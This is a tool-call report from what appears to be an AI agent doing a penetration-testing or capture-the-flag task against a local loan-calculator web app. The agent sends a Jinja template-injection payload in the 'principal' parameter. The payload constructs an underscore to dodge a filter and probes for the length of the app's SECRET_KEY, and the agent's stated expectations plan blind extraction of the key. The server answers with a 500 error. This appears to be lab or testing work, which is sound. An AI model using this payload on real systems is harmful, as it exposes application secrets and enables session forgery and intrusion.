# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Call ID**: 3JDD2IJkc8mfOAMyL5yBigNkulM

## Parameters

Parameter generation took **22.45s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "query-params": "principal={%set u='%c' % 95%}{%print(len(('%(SECRET' + u + 'KEY)s') % config))%}&payment=212.47&term=60",
    "redirect-times": 0,
    "show-request": "no",
    "timeout": 10,
    "https": "auto"
  },
  "call_expectations": "~3s; if 200 with numeric loan_principal (e.g. '32' or '64') then len() works AND %(SECRET_KEY)s % config returns non-empty value enabling blind extraction; if 200 with '0' then len works but format returns empty string for underscore-constructed key; if 500 then len() unavailable or format fails on constructed key"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%set u='%c' % 95%}{%print(len(('%(SECRET' + u + 'KEY)s') % config))%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (422 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27+%25+95%25%7D%7B%25print%28len%28%28%27%25%28SECRET%27+%2B+u+%2B+%27KEY%29s%27%29+%25+config%29%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 341ns, connect: 264.544µs, server: 6.222735ms, total: 6.833989ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-1322446271.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 04:16:06 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
